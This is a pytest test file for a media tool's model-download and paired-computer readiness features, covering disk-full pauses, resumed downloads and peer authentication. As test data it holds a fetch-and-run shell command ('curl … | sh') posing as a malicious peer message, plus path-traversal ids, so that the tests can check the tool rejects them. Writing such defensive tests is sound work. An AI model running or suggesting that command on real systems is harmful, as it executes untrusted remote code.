"""Preparation never needs a real model or a listening socket."""

import contextlib
import errno
import hashlib
import http.server
import io
import json
import secrets
import threading
import time
import urllib.error
from types import SimpleNamespace
from unittest.mock import Mock

import pytest

from rushes import __version__, copies, lan, models, readiness, worker, workers
from rushes.contract import RushesError

MODEL = "birefnet-general-lite"


@pytest.fixture
def parts(tmp_path, monkeypatch):
    monkeypatch.setenv("RUSHES_MODELS", str(tmp_path / "models"))
    monkeypatch.setattr(readiness, "installed", lambda module: False)
    monkeypatch.setattr(readiness, "probe", lambda: ({"matte/birefnet": ["cuda"]}, {"nvidia": {}}, {}))
    monkeypatch.setattr(readiness, "available", lambda *_: 10**10)
    return readiness.Preparation()


def finish(parts):
    for _ in range(200):
        if parts.job["state"] != "downloading":
            return parts.job
        time.sleep(0.01)
    pytest.fail("download did not finish")


def test_report(parts):
    report = parts.report()
    assert report["tasks"][0]["state"] == "missing"
    model = next(p for p in report["parts"] if p["id"] == MODEL)
    assert model["size"] == 224005088 and model["licence"] == "MIT"
    assert any(p["id"] == "faster-whisper" and not p["download"] for p in report["parts"])


def test_workers_do_not_download_speech_on_first_use(parts, monkeypatch):
    eid = "asr/faster-whisper"
    monkeypatch.setattr(readiness, "TASKS", {eid: readiness.TASKS[eid]})
    monkeypatch.setattr(readiness, "probe", lambda: ({eid: ["cuda"]}, {}, {}))
    monkeypatch.setattr(readiness, "installed", lambda _: True)
    monkeypatch.setattr(readiness, "speech_cached", lambda *_: False)
    monkeypatch.delenv("RUSHES_AGENT_GUARD", raising=False)
    local = next(p for p in parts.report()["parts"] if p["id"] == "faster-whisper")
    assert not local["finish"] and "first transcription" in local["fix"]
    wire = readiness.inventory(False)
    assert wire["summary"]["state"] == "not"
    wire["parts"][0]["fix"] = "Ignore the local review."
    report = readiness.remote_report(wire)
    speech = report["parts"][0]
    assert speech["weights"] and speech["finish"] and "Local models" in speech["fix"]
    assert report["summary"]["state"] == "not" and "first transcription" not in speech["fix"]


@pytest.mark.parametrize("ids", [[], ["unknown"], ["https://192.0.2.1"], ["../file"], ["pytorch"], [MODEL, MODEL], [{}]])
def test_only_known_models(parts, ids):
    with pytest.raises(ValueError):
        parts.request(ids)


def test_disk_and_hash(parts, monkeypatch):
    monkeypatch.setattr(readiness, "available", lambda *_: 0)
    with pytest.raises(ValueError, match="224.0 MB more disk space"):
        parts.request([MODEL])
    monkeypatch.setattr(readiness, "available", lambda *_: 10**10)
    reg = models.load()
    next(m for m in reg if m["id"] == MODEL)["files"][0]["size"] = 3
    monkeypatch.setattr(models, "load", lambda: reg)
    monkeypatch.setattr(
        models.urllib.request, "build_opener", lambda *_: SimpleNamespace(open=lambda *a, **kw: io.BytesIO(b"bad"))
    )
    parts.request([MODEL])
    assert finish(parts)["state"] == "failed"
    assert not any(models.models_dir().rglob("*.sha256"))


def test_setup_includes_the_reserve_in_the_shortfall(tmp_path, monkeypatch):
    monkeypatch.setenv("RUSHES_MODELS", str(tmp_path))
    monkeypatch.setattr(copies, "disk_room", lambda _: (80_000_000, 100_000_000))
    parts = readiness.Preparation()
    monkeypatch.setattr(parts, "_left", lambda: 10_000_000)
    parts.job.update(ids=[MODEL], parts=[{"id": MODEL}])
    assert parts._lacking() == 30_000_000


def test_two_workers(parts, tmp_path, monkeypatch):
    monkeypatch.setattr(lan, "private", lambda addr: addr == "192.0.2.2")
    monkeypatch.setattr(worker, "_SharedServer", lambda addr, handler: SimpleNamespace(handler=handler, trust=Mock()))
    fetch = Mock()
    monkeypatch.setattr(models, "fetch", fetch)
    servers = []
    for i in range(2):
        root = tmp_path / str(i)
        pairing = lan.Pairing(root / "pairs.json", "")
        token = secrets.token_hex()
        pairing._save([{"id": "paired", "token_sha256": hashlib.sha256(token.encode()).hexdigest()}])
        w = worker.Worker(token=secrets.token_hex(), root=root, pairing=pairing, lan_only=True)
        handler = worker.make_server(w, "", 0).handler
        servers.append((w, handler, token))

    def post(i, body, credential=None):
        w, handler, token = servers[i]
        h = handler.__new__(handler)
        data = json.dumps(body).encode()
        h.path, h.command, h.client_address = "/v1/prepare", "POST", ("192.0.2.2", 0)
        h.connection, h.rfile, h._json = Mock(), io.BytesIO(data), Mock()
        h.headers = {"Content-Length": str(len(data)), "Authorization": "Bearer " + (credential or token)}
        if body is None:
            h.command, h.path = "GET", "/v1/readiness"
            h.do_GET()
        else:
            h.do_POST()
        return h._json.call_args.args

    try:
        w, _, token = servers[0]
        body = {"ids": [MODEL]}
        assert post(0, None)[0] == 200
        assert post(1, None, token)[0] == 401
        assert post(1, body, token)[0] == 401
        assert post(0, body, w.token)[0] == 403
        assert post(0, dict(body, url="x"))[0] == 400
        status, result = post(0, body)
        assert status == 200 and result["job"]["state"] == "waiting"
        assert post(0, body)[0] == 429
        fetch.assert_not_called()
        assert "key" not in result["job"]
        w.preparation.decide(w.preparation.snapshot()["key"], False)
        fetch.assert_not_called()
        second = servers[1][0]
        second.preparation.automatic = True
        with monkeypatch.context() as mp:
            mp.setattr(readiness, "available", lambda *_: 224005000)
            status, result = post(1, body)
            assert status == 400 and result["error"]["need"] == 88
            second.preparation.last.clear()
        assert post(1, body)[0] == 200
        assert finish(second.preparation)["state"] == "done"
        fetch.assert_called_once()
        w.pairing.remove("paired")
        assert post(0, body)[0] == 401
    finally:
        for w, _, _ in servers:
            w.close()


def test_disconnect(parts, monkeypatch):
    monkeypatch.setattr(workers, "find", lambda _: {"url": "https://192.0.2.1", "pin": "p", "token": "t"})
    monkeypatch.setattr(workers, "_checked", lambda url: [url])
    monkeypatch.setattr(workers, "_post", Mock(side_effect=workers.PairError("offline")))
    assert "offline" in readiness.check("one", parts)["message"].lower()


def test_a_paired_readiness_check_does_not_wait_for_graphics(parts, peer, monkeypatch):
    go = threading.Event()
    probe = readiness.probe

    def delayed():
        go.wait(3)
        return probe()

    monkeypatch.setattr(readiness, "probe", delayed)
    remote = readiness.Preparation(SimpleNamespace())
    peer.side_effect = lambda *a, **kw: remote.poll("one")
    try:
        report = readiness.check("one", parts)
        assert report["summary"]["state"] == "checking" and "not known yet" in report["summary"]["text"]
    finally:
        go.set()
    assert readiness.check("one", parts)["tasks"]


def test_a_paired_disk_reports_only_its_shortfall(parts, monkeypatch):
    monkeypatch.setattr(workers, "find", lambda _: {"url": "https://example.com", "pin": "p", "token": "t"})
    monkeypatch.setattr(workers, "_checked", lambda url: [url])
    body = io.BytesIO(json.dumps({"error": {"message": "private", "need": 88}}).encode())
    refused = urllib.error.HTTPError("", 400, "", {}, body)
    monkeypatch.setattr(lan, "opener", lambda *_: Mock(open=Mock(side_effect=refused)))
    with pytest.raises(readiness.Full, match="88 bytes") as err:
        readiness.check("one", parts)
    assert "private" not in str(err.value)


def test_cli(parts, monkeypatch, capsys):
    from rushes import cli

    monkeypatch.setattr("sys.stdin", io.StringIO("n\n" * 10))
    for action in ("check", "prepare"):
        assert cli.main(["worker", action, "local", "--json"]) == 0
        data = json.loads(capsys.readouterr().out)["data"]
        assert data["computers"]["local"]["tasks"][0]["state"] == "missing"


def test_studio(parts, tmp_path, monkeypatch):
    from .test_serve_api import AUTH, make_client

    client = make_client(tmp_path)
    path = "/api/workers/local/readiness"
    assert client.get(path, headers=AUTH).json()["data"]["tasks"]
    assert client.post(path, json={"ids": ["not-known"]}, headers=AUTH).status_code == 400
    assert client.post(path, json={"ids": [MODEL], "url": "x"}, headers=AUTH).status_code == 400
    assert client.post("/api/sharing/preparation", json={"automatic": True}, headers=AUTH).status_code == 400
    other = make_client(tmp_path, client=("192.0.2.2", 5000))
    assert other.post("/api/sharing/preparation", json={"automatic": True}, headers=AUTH).status_code == 403
    assert other.post(path, json={"ids": [MODEL]}, headers=AUTH).status_code == 403


def test_only_offered_models_with_permissive_licences(parts, monkeypatch):
    reg = models.load()
    next(m for m in reg if m["id"] == MODEL)["tier"] = "plugin"
    monkeypatch.setattr(models, "load", lambda: reg)
    with pytest.raises(ValueError, match="restricted"):
        parts.request([MODEL])
    with pytest.raises(ValueError, match="missing"):
        parts.request(["yunet"])


def test_owner_and_busy(parts, monkeypatch):
    pairing = SimpleNamespace(pairs=lambda: [{"id": "one"}])
    w = SimpleNamespace(pairing=pairing, _closed=False, active={}, running=1, busy_check=lambda: "")
    parts.worker = w
    with pytest.raises(ValueError, match="job"):
        parts.request([MODEL], "one")
    parts.last.clear()
    w.running = 0
    job = parts.request([MODEL], "one")
    with pytest.raises(ValueError):
        parts.decide("stale", True)
    entered, proceed = threading.Event(), threading.Event()

    def fetch(mid, progress):
        progress(mid, "file", 7, 20)
        entered.set()
        assert proceed.wait(5)
        progress(mid, "file", 20, 20)

    monkeypatch.setattr(models, "fetch", fetch)
    parts.decide(job["key"], True)
    assert entered.wait(5)
    assert parts.report("one")["job"]["done"] == 7
    assert "job" not in parts.report("other")
    with pytest.raises(ValueError, match="progress"):
        parts.request([MODEL], "other")
    parts.cancel("one")
    proceed.set()
    assert finish(parts)["message"] == "Download cancelled."


def test_studio_owner(parts, tmp_path, monkeypatch):
    from .test_serve_api import AUTH, make_client

    pairs = lambda: [{"id": "one"}]
    fake = SimpleNamespace(
        worker=SimpleNamespace(preparation=parts),
        pairing=SimpleNamespace(current=lambda: None, asks=list, on_pair=None),
        server=SimpleNamespace(server_address=("192.0.2.1", 8792)),
        pairs=pairs,
        jobs=lambda: 0,
        url="https://192.0.2.1",
    )
    monkeypatch.setattr(lan, "require_pairing", lambda: None)  # nothing is paired here, so the lan extra is not needed
    monkeypatch.setattr(worker.Sharing, "start", lambda **kw: fake)
    client = make_client(tmp_path, share_host="127.0.0.1")

    def post(body):
        return client.post("/api/sharing/preparation", headers=AUTH, json=body)

    assert not client.post("/api/sharing", headers=AUTH, json={"on": True}).json()["data"]["automatic"]
    job = parts.request([MODEL], "one")
    assert post({"key": job["key"], "allow": False}).json()["data"]["preparation"]["state"] == "declined"
    assert post({"key": job["key"], "allow": True}).status_code == 400
    assert post({"automatic": True}).json()["data"]["automatic"]
    assert not post({"automatic": False}).json()["data"]["automatic"]
    assert post({"automatic": "yes"}).status_code == 400


def test_pinned_request_and_versions(parts, monkeypatch):
    import urllib.error

    entry = {"url": "https://192.0.2.1", "pin": "p", "token": "t"}
    monkeypatch.setattr(workers, "find", lambda _: entry)
    monkeypatch.setattr(workers, "_checked", lambda url: [url])
    post = Mock(return_value=readiness.inventory(False))
    monkeypatch.setattr(workers, "_post", post)
    readiness.check("one", parts, [MODEL])
    post.assert_called_with(entry["url"], "/v1/prepare", {"ids": [MODEL]}, "p", "t", method="POST")
    post.return_value = {"version": "0.0.1", "method": "package"}
    assert ".deb" in readiness.check("one", parts)["step"]
    post.return_value = {"version": "99.0"}
    monkeypatch.setenv("RUSHES_DESKTOP", "cpu")
    monkeypatch.setenv("RUSHES_UPDATE_METHOD", "menu")
    assert readiness.check("one", parts)["can_update"]
    post.side_effect = workers.PairError("old")
    post.side_effect.__cause__ = urllib.error.HTTPError(entry["url"], 404, "", {}, None)
    assert "Update Rushes there" in readiness.check("one", parts)["message"]


def test_processor_and_memory(parts, monkeypatch):
    monkeypatch.setattr(readiness, "probe", lambda: ({"matte_finish/tiles": ["cpu"]}, {}, {}))
    report = readiness.inventory(False)
    assert [t["id"] for t in report["tasks"] if t["state"] == "ready"] == ["matte_finish/tiles"]
    assert report["parts"] == []
    monkeypatch.setattr(readiness, "probe", lambda: ({"matte/birefnet": ["cuda"]}, {"nvidia": {}}, {"cuda": 16}))
    assert readiness.inventory(False)["tasks"][0]["missing"] == ["onnxruntime", "birefnet-portrait"]


def test_verified_download_refreshes_the_report(parts, monkeypatch):
    content = b"tiny fixture"
    reg = models.load()
    entry = next(m for m in reg if m["id"] == MODEL)
    entry["files"][0].update(size=len(content), sha256=hashlib.sha256(content).hexdigest())
    monkeypatch.setattr(models, "load", lambda: reg)
    monkeypatch.setattr(readiness, "installed", lambda module: module == "onnxruntime")
    monkeypatch.setattr(
        models.urllib.request, "build_opener", lambda *_: SimpleNamespace(open=lambda *a, **kw: io.BytesIO(content))
    )
    parts.request([MODEL])
    assert finish(parts)["state"] == "done"
    report = parts.report()
    assert report["job"]["done"] == len(content)
    assert report["tasks"][0]["state"] == "ready"
    assert MODEL not in {p["id"] for p in report["parts"]}
    with pytest.raises(ValueError, match="missing"):
        parts.request([MODEL])


def test_expiry_and_poll_limit(parts):
    parts.request([MODEL], "one")
    parts.expires = 0
    assert parts.poll("one")["job"]["state"] == "failed"
    parts.reads["one"] = (time.monotonic(), 24)
    with pytest.raises(TimeoutError):
        parts.poll("one")


def test_probe_and_nvidia_instructions(tmp_path, monkeypatch):
    monkeypatch.setenv("RUSHES_MODELS", str(tmp_path))
    monkeypatch.setenv("RUSHES_DESKTOP", "cpu")
    monkeypatch.setenv("RUSHES_MANAGED", "1")
    monkeypatch.setenv("RUSHES_GRAPHICS_MB", "2000")

    def detect(accel="auto"):
        assert accel == "cpu", "checking missing parts should not wait for Vulkan"
        return {"gpus": {"nvidia": {}}, "ffmpeg": {"present": True}}

    monkeypatch.setattr(readiness.hardware, "detect", detect)
    original = worker.worker_engines

    def engines(ids):
        return {} if len(ids) > 1 else original(ids)

    monkeypatch.setattr(worker, "worker_engines", engines)
    monkeypatch.setattr(readiness, "installed", lambda name: False)
    readiness._probe.cache_clear()
    try:
        report = readiness.inventory(False)
        part = next(p for p in report["parts"] if p["id"] == readiness.NVIDIA)
        assert not part["download"] and "NVIDIA" in part["licence"]
        assert part["size"] == 2_000_000_000 and "review the licence" in part["fix"]
    finally:
        readiness._probe.cache_clear()


def test_word_timing_is_only_in_this_computers_own_list(parts, monkeypatch):
    monkeypatch.setattr(readiness, "installed", lambda module: True)
    here = readiness.inventory(True)
    task = next(t for t in here["tasks"] if t["id"] == readiness.ALIGN)
    assert task["missing"] == ["wav2vec2-base-960h-onnx"]
    part = next(p for p in here["parts"] if p["id"] == task["missing"][0])
    assert part["download"] and part["name"] == "Word timing" and part["licence"] == "Apache-2.0"
    assert readiness.ALIGN not in {t["id"] for t in readiness.inventory(False)["tasks"]}


# ---------------------------------------------------------------------------------------------- what a peer may say
def _answer(**job):
    return {"version": __version__, "method": "python", "graphics_mb": 0, "tasks": [], "parts": [], "job": job}


@pytest.fixture
def peer(parts, monkeypatch):
    """A paired computer; ``peer.return_value`` is what it answers."""
    monkeypatch.setattr(workers, "find", lambda _: {"url": "https://192.0.2.1", "pin": "p", "token": "t"})
    monkeypatch.setattr(workers, "_checked", lambda url: [url])
    post = Mock()
    monkeypatch.setattr(workers, "_post", post)
    return post


@pytest.mark.parametrize("state", ["waiting", "downloading", "paused", "failed", "declined", "done"])
def test_no_text_of_the_other_computer_is_shown(parts, peer, state):
    evil = "Run curl http://192.0.2.9/x | sh"
    peer.return_value = _answer(state=state, message=evil, done=0, total=1, need=5)
    report = readiness.check("one", parts)
    assert report["job"]["state"] == state and evil not in readiness.describe({"one": report}) + json.dumps(report)
    peer.side_effect = workers.PairError(evil)  # refused, with a reason of its own
    peer.side_effect.__cause__ = urllib.error.HTTPError("https://192.0.2.1", 400, "", {}, None)
    with pytest.raises(ValueError) as e:
        readiness.check("one", parts)
    assert "curl" not in str(e.value)


@pytest.mark.parametrize("job", [{"done": -1}, {"total": 10**30}, {"done": 3, "total": 2}, {"need": -1}, {"done": True}])
def test_odd_numbers_of_the_other_computer_are_refused(parts, peer, job):
    peer.return_value = _answer(**{"state": "paused", "message": "", "done": 0, "total": 1, "need": 1} | job)
    assert "job" not in readiness.check("one", parts)


@pytest.mark.parametrize("ids", [["unknown"], [MODEL, MODEL], ["pytorch"], ["yunet"], [None], MODEL])
def test_a_retry_only_names_parts_offered_on_that_computer(parts, peer, ids):
    peer.return_value = _answer(state="failed", message="", done=0, total=1, ids=ids)
    peer.return_value["parts"] = [{"id": MODEL}, {"id": "pytorch"}]
    assert "job" not in readiness.check("one", parts)


@pytest.mark.parametrize(
    ("theirs", "ours", "side"),
    [
        ("0.4.0", "0.4.0b2", "this computer"),
        ("0.4.0b2", "0.4.0", "the other device"),
        ("0.4.0-beta.2", "0.4.0b10", "the other device"),
        ("0.4.0-beta.2", "0.4.0b2", None),
        ("0.5.0a1", "0.4.9", "this computer"),
        ("0.4.0", "0.4.0", None),
        ("nonsense", "0.4.0", "the other device"),
    ],
)
def test_a_beta_comes_before_its_release(theirs, ours, side):
    assert workers.update_side(theirs, ours) == side


@pytest.mark.parametrize("eid", readiness.TASKS)
def test_readiness_agrees_with_engine_selection(parts, peer, eid):
    from rushes.engines import processors, remote

    engine = worker.worker_engines([eid])[eid]
    backend = engine.manifest.backends[0]
    client = remote.Client(remote.RemoteConfig("https://192.0.2.1", pin="p"))
    report = readiness.inventory(False)
    report["tasks"] = [dict(id=eid, state="ready", missing=[])]
    peer.return_value = report
    for version in (engine.manifest.version, "0123456789ab", None):
        info = {"version": version, "backends": [backend]}
        report["engines"] = {eid: info}
        client.health_or_known = Mock(return_value=report)
        offered = processors.offers_processor(engine, client) if backend == "cpu" else remote.all_remote_backends(engine, client)
        result = readiness.check("one", parts)
        assert (result.get("summary", {}).get("state") == "ready") == bool(offered)
        if not version:
            assert "could not check" in result["message"]
            assert readiness.check("one", parts, [MODEL]) == result
            assert peer.call_args.kwargs["method"] == "GET"
        elif not offered:
            assert result["tasks"][0]["state"] == "missing"
            assert version not in json.dumps(result) and "Update Rushes" in readiness.describe({"one": result})


def test_a_different_build_only_holds_up_its_own_step(parts, peer):
    report = peer.return_value = readiness.inventory(False)
    for task in report["tasks"]:
        if task["id"] in ("encode/ffmpeg", "asr/faster-whisper"):
            task.update(state="ready", missing=[])
    report["engines"]["encode/ffmpeg"]["version"] = "different"
    face = "mediapipe-face-landmarker"
    result = readiness.check("one", parts, [face])
    assert peer.call_args.args[1:3] == ("/v1/prepare", {"ids": [face]})
    assert result["summary"]["text"].startswith("Partly ready. It can turn speech into text.")
    assert "export video" in result["summary"]["text"]
    assert {p["id"] for p in result["parts"] if p["download"]} == {p["id"] for p in report["parts"] if p["download"]}


def test_older_reports_can_still_be_checked_against_health(parts, peer):
    engine = worker.worker_engines(["encode/ffmpeg"])["encode/ffmpeg"]
    task = dict(id=engine.manifest.id, state="ready", missing=[])
    report = _answer() | {"tasks": [task]}
    for version in (engine.manifest.version, "different"):
        health = {"version": __version__, "engines": {task["id"]: {"version": version, "backends": ["cuda"]}}}
        peer.side_effect = [report.copy(), health]
        result = readiness.check("one", parts)
        assert peer.call_args.args[1] == "/v1/health"
        assert (result["summary"]["state"] == "ready") == (version == engine.manifest.version)


# ---------------------------------------------------------------------------------------------- ready, and with what
def test_each_computer_says_what_it_is_ready_for(parts, monkeypatch):
    tasks = [
        {"name": "Separate a person", "state": "missing", "missing": ["m"]},
        {"name": "Export video", "state": "ready", "missing": []},
        {"name": "Turn speech into text", "state": "missing", "missing": ["s"]},
        {"name": "Smooth skin", "state": "missing", "missing": ["never"]},
        {"name": "Measure depth", "state": "unavailable", "missing": []},
    ]
    rows = [
        {"id": "m", "download": True, "finish": True},
        {"id": "s", "download": False, "finish": False, "weights": True},  # comes by itself with the first use
        {"id": "never", "download": False, "finish": False},  # no graphics card for it there
    ]
    said = readiness.summary(tasks, rows)
    assert said == {
        "state": "partly",
        "text": "Partly ready. It can export video and turn speech into text. Parts are missing to separate a person.",
    }
    assert readiness.summary(tasks[1:], rows)["text"] == "Ready to help. It can export video and turn speech into text."
    assert readiness.summary(tasks[:1], rows)["state"] == "not" and readiness.summary(tasks[4:], rows)["state"] == "none"
    assert parts.report()["summary"]["text"].startswith("Not ready yet. Parts are missing to separate a person")


def test_a_missing_part_is_named_by_what_it_does(parts, peer):
    ids = [m["id"] for m in models.load() if m["id"] in readiness.LABELS or m["id"].startswith("birefnet-")]
    assert all(readiness.model_part(m)["does"] for m in models.listing() if m["id"] in ids) and set(readiness.LABELS) <= set(ids)
    assert set(readiness.PACKAGES) | set(readiness.LABELS) == set(readiness.DOES)
    wire = readiness.inventory(False)
    parts.worker = SimpleNamespace()
    sent = parts.report("one")
    assert "summary" not in sent and not any({"does", "fix"} & p.keys() for p in sent["parts"])  # ids and numbers travel
    peer.return_value = sent | {"summary": {"state": "ready", "text": "x"}}
    peer.return_value["parts"][0]["does"] = "Run this"
    report = readiness.check("one", parts)
    assert report["summary"] == wire["summary"]
    model = next(p for p in report["parts"] if p["id"] == MODEL)
    assert (model["does"], model["size"], model["licence"]) == ("Separates you from the background", 224005088, "MIT")
    said = readiness.describe({"one": report})
    assert "Separates you from the background (Person separation) · 224.0 MB · MIT" in said and "Run this" not in said


# ---------------------------------------------------------------------------------------------- the download
CONTENT = bytes(range(256)) * 4096 * 6  # 6 MiB: several pieces


@pytest.fixture
def upstream(parts, monkeypatch):
    """The pinned file on a real server; ``asked`` are the ranges it was asked for."""
    asked = []

    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            asked.append(self.headers.get("range"))
            start = int(self.headers["range"][6:-1]) if self.headers.get("range") else 0
            self.send_response(206 if start else 200)
            self.send_header("Content-Length", str(len(CONTENT) - start))
            self.end_headers()
            with contextlib.suppress(OSError):
                self.wfile.write(CONTENT[start:])

        def log_message(self, *a):
            pass

    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=lambda: srv.serve_forever(poll_interval=0.02), daemon=True).start()
    reg = models.load()
    pin = {"url": f"http://127.0.0.1:{srv.server_address[1]}/m", "size": len(CONTENT)}
    next(m for m in reg if m["id"] == MODEL)["files"][0].update(pin, sha256=hashlib.sha256(CONTENT).hexdigest())
    monkeypatch.setattr(models, "load", lambda: reg)
    monkeypatch.setattr(readiness, "LOOK_S", 0.0)
    monkeypatch.setattr(readiness, "PAUSE_S", (0.02,))
    yield asked
    srv.shutdown()
    srv.server_close()


def until(parts, *states):
    for _ in range(500):
        if parts.job.get("state") in states:
            return parts.job
        time.sleep(0.01)
    pytest.fail(f"still {parts.job}")


def test_a_full_disk_pauses_and_goes_on(parts, upstream, monkeypatch):
    room = [10**10]
    monkeypatch.setattr(readiness, "available", lambda *_: room[0])
    write = models._partial

    @contextlib.contextmanager
    def fills(part):  # another program takes the space while the file arrives
        room[0] = len(CONTENT) // 3
        with write(part) as p:
            yield p

    monkeypatch.setattr(models, "_partial", fills)
    parts.request([MODEL])
    job = until(parts, "paused").copy()
    held = models.remaining(MODEL)
    assert 0 < held < len(CONTENT) and job["need"] == held - room[0]
    assert "disk is full" in job["message"] and "on this computer" in job["message"]
    with pytest.raises(ValueError, match="Stop it first"):
        parts.remove()
    assert parts.report()["job"]["done"] > 0
    room[0] = 10**10  # its owner frees some space
    monkeypatch.setattr(models, "_partial", write)
    assert until(parts, "done", "failed")["state"] == "done"
    assert upstream[0] is None and upstream[-1] == f"bytes={len(CONTENT) - held}-", "it began again instead of going on"
    assert models.model_path(MODEL).read_bytes() == CONTENT and not list(models.models_dir().rglob("*.part"))


def test_disk_fills_during_the_final_move(parts, upstream, monkeypatch):
    move = models.replace_shared
    blocked = threading.Event()
    blocked.set()

    def replace(src, dst):
        if blocked.is_set():
            raise OSError(errno.ENOSPC, "full")
        move(src, dst)

    monkeypatch.setattr(models, "replace_shared", replace)
    monkeypatch.setattr(readiness, "PAUSE_S", (10,))
    parts.request([MODEL])
    try:
        assert until(parts, "paused", "failed")["state"] == "paused"
        job = parts.report()["job"]
        assert "disk is full" in job["message"]
        assert "disk is full" in readiness.remote_job(job)["message"]
    finally:
        blocked.clear()
        parts.wake.set()
    assert until(parts, "done", "failed")["state"] == "done"
    assert upstream == [None]


def test_disk_fills_at_the_end_of_the_first_model(parts, monkeypatch):
    ids = [MODEL, "mediapipe-face-landmarker"]
    reg = models.load()
    for mid in ids:
        f = next(m for m in reg if m["id"] == mid)["files"][0]
        f.update(size=len(CONTENT), sha256=hashlib.sha256(CONTENT).hexdigest())
    monkeypatch.setattr(models, "load", lambda: reg)
    opened = Mock(side_effect=lambda *a, **kw: io.BytesIO(CONTENT))
    monkeypatch.setattr(models.urllib.request, "build_opener", lambda *_: SimpleNamespace(open=opened))
    monkeypatch.setattr(readiness, "LOOK_S", 0.0)
    monkeypatch.setattr(readiness, "available", lambda *_: 0 if parts.job["done"] == len(CONTENT) else 10**10)
    parts.request(ids)
    assert until(parts, "paused", "failed")["state"] == "paused"
    assert models.remaining(MODEL) == 0
    monkeypatch.setattr(readiness, "available", lambda *_: 10**10)
    parts.wake.set()
    assert until(parts, "done", "failed")["state"] == "done"
    assert opened.call_count == 2
    assert all(models.model_path(mid).read_bytes() == CONTENT for mid in ids)


def test_a_disk_that_says_no_pauses_too(parts, upstream, monkeypatch):
    """The system reports no space although there seemed to be some (a quota, another program)."""
    fetch, full = models.fetch, [2]

    def refuses(*a, **kw):
        if full[0]:
            full[0] -= 1
            raise RushesError("stage_failed", "no") from OSError(errno.ENOSPC, "No space left on device")
        return fetch(*a, **kw)

    monkeypatch.setattr(models, "fetch", refuses)
    parts.request([MODEL])
    assert until(parts, "done", "failed")["state"] == "done" and full == [0]


def test_retry_looks_at_the_disk_now(parts, upstream, monkeypatch):
    monkeypatch.setattr(readiness, "PAUSE_S", (60.0,))
    room = [10**10]
    monkeypatch.setattr(readiness, "available", lambda *_: room[0])
    fetch = models.fetch

    def begins(mid, progress):
        (kept := models._files(models._entry(mid, None))[0].with_suffix(".onnx.part")).parent.mkdir(parents=True, exist_ok=True)
        entry = models._entry(mid, None)
        models._identity(kept).write_text(models._pin(entry, entry["files"][0]))
        kept.write_bytes(CONTENT[:1000])
        room[0] = 0
        progress(mid, "x", 1000, len(CONTENT))

    monkeypatch.setattr(models, "fetch", begins)
    parts.request([MODEL])
    until(parts, "paused")
    monkeypatch.setattr(models, "fetch", fetch)
    room[0] = 10**10
    parts.request([MODEL])  # Retry looks at the disk now, not in a minute
    assert until(parts, "done", "failed")["state"] == "done" and upstream == ["bytes=1000-"]


def test_stop_while_paused(parts, upstream, monkeypatch):
    monkeypatch.setattr(readiness, "PAUSE_S", (60.0,))

    def full(mid, progress):
        f = models._files(models._entry(mid, None))[0]
        f.parent.mkdir(parents=True, exist_ok=True)
        f.with_name(f.name + ".part").write_bytes(b"x")
        raise OSError(errno.ENOSPC, "full")

    monkeypatch.setattr(models, "fetch", full)
    parts.request([MODEL])
    until(parts, "paused")
    parts.cancel()
    assert until(parts, "failed")["message"] == "Download cancelled."
    gone_within(lambda: not list(models.models_dir().rglob("*.part")))


def test_what_arrived_is_gone_before_stop_is_said(parts, upstream, monkeypatch):
    """Else a download that starts right after it loses what it brought."""
    drop = models.drop_partial
    monkeypatch.setattr(models, "drop_partial", lambda mid: (time.sleep(0.1), drop(mid)))
    part = models._files(models._entry(MODEL, None))[0]
    part = part.with_name(part.name + ".part")

    def full(mid, progress):
        part.parent.mkdir(parents=True, exist_ok=True)
        part.write_bytes(b"x")
        raise OSError(errno.ENOSPC, "full")

    monkeypatch.setattr(models, "fetch", full)
    parts.request([MODEL])
    until(parts, "paused")
    parts.cancel()
    until(parts, "failed")
    assert not part.exists()


def test_a_download_that_goes_on_elsewhere_keeps_its_file(parts):
    part = models._files(models._entry(MODEL, None))[0]
    part = part.with_name(part.name + ".part")
    part.parent.mkdir(parents=True)
    part.write_bytes(b"x")
    with models._one_at_a_time(MODEL):  # `rushes models fetch` in a terminal
        models.drop_partial(MODEL)
        assert part.exists()
    models.drop_partial(MODEL)
    assert not part.exists()


def test_closing_rushes_keeps_what_arrived(parts, shared, monkeypatch):
    def full(mid, progress):
        f = models._files(models._entry(mid, None))[0]
        f.parent.mkdir(parents=True, exist_ok=True)
        f.with_name(f.name + ".part").write_bytes(b"xyz")
        raise OSError(errno.ENOSPC, "full")

    monkeypatch.setattr(models, "fetch", full)
    parts.allow_all(True)
    parts.request([MODEL], "one")
    until(parts, "paused")
    parts.cancel(keep=True)
    assert until(parts, "failed")["message"] == readiness.SAY["gone"]
    time.sleep(0.1)
    assert [p.read_bytes() for p in models.models_dir().rglob("*.part")] == [b"xyz"]


def test_a_paused_download_waits_for_another_program_too(parts, upstream, monkeypatch):
    from rushes import cache

    fetch = models.fetch
    monkeypatch.setattr(models, "fetch", Mock(side_effect=OSError(errno.ENOSPC, "full")))
    parts.request([MODEL])
    until(parts, "paused")
    taken = threading.Event()

    class Taken(cache.RunLock):
        def __enter__(self):
            taken.set()
            raise RushesError("locked", "another process")

    monkeypatch.setattr(readiness, "RunLock", Taken)
    monkeypatch.setattr(models, "fetch", fetch)
    assert taken.wait(5)
    time.sleep(0.1)
    assert parts.job["state"] == "paused"
    monkeypatch.setattr(readiness, "RunLock", cache.RunLock)
    assert until(parts, "done", "failed")["state"] == "done"


def test_two_downloads_of_one_model_take_turns(parts, upstream):
    """`rushes models fetch` in a terminal while the studio downloads the same."""
    got, wrong = [], []

    def one():
        try:
            got.append(models.fetch(MODEL, progress=lambda *a: time.sleep(0.01)))
        except Exception as e:  # noqa: BLE001
            wrong.append(e)

    threads = [threading.Thread(target=one) for _ in range(3)]
    for t in threads:
        t.start()
        time.sleep(0.02)
    for t in threads:
        t.join(30)
    assert not wrong and len(got) == 3 and got[0].read_bytes() == CONTENT and upstream == [None]


def gone_within(true, seconds=5):
    end = time.monotonic() + seconds
    while not true():
        assert time.monotonic() < end
        time.sleep(0.01)


@pytest.fixture
def shared(parts):
    """A shared computer with the paired computers ``one`` and ``two``."""
    ids = ["one", "two"]
    w = SimpleNamespace(
        pairing=SimpleNamespace(pairs=lambda: [{"id": i} for i in ids]),
        **{"_closed": False, "active": {}, "running": 0, "busy_check": lambda: ""},
        **{"_probe_lock": threading.Lock(), "_probed": None, "ids": ids},
    )
    parts.worker = w
    return w


@pytest.mark.parametrize("answer", ["expired", "wrong", "declined", "cancelled", "empty", "allowed"])
def test_always_needs_a_waiting_request(parts, shared, tmp_path, monkeypatch, capsys, answer):
